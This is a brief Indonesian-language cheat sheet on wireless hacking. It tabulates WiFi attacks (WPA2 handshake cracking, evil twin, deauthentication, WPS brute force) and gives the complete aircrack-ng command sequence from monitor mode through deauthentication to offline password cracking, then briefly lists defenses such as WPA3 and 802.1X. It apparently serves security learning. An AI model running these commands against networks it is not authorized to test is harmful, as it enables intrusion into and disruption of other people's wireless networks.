# 📡 Wireless Hacking

## Apa itu?
Mengeksploitasi jaringan nirkabel — WiFi, Bluetooth, RFID, NFC.

## WiFi Attacks

| Serangan | Tools | Penjelasan |
|----------|-------|------------|
| **WPA2 Crack** | Aircrack-ng | Capture handshake → crack offline |
| **Evil Twin** | Fluxion | WiFi palsu → user connect ke kita |
| **Deauth** | Aireplay-ng | Putuskan user dari WiFi asli |
| **WPS** | Reaver | Brute force WPS PIN |

## Perintah WiFi
```bash
# Monitor mode
airmon-ng start wlan0

# Scan
airodump-ng wlan0mon

# Capture handshake
airodump-ng -c 6 --bssid XX:XX -w capture wlan0mon

# Deauth (untuk capture handshake)
aireplay-ng --deauth 10 -a XX:XX wlan0mon

# Crack
aircrack-ng -w rockyou.txt capture-01.cap
```

## Pertahanan
- ✅ **WPA3** (bukan WPA2!)
- ✅ **802.1X enterprise**
- ✅ **Wireless IDS/IPS**
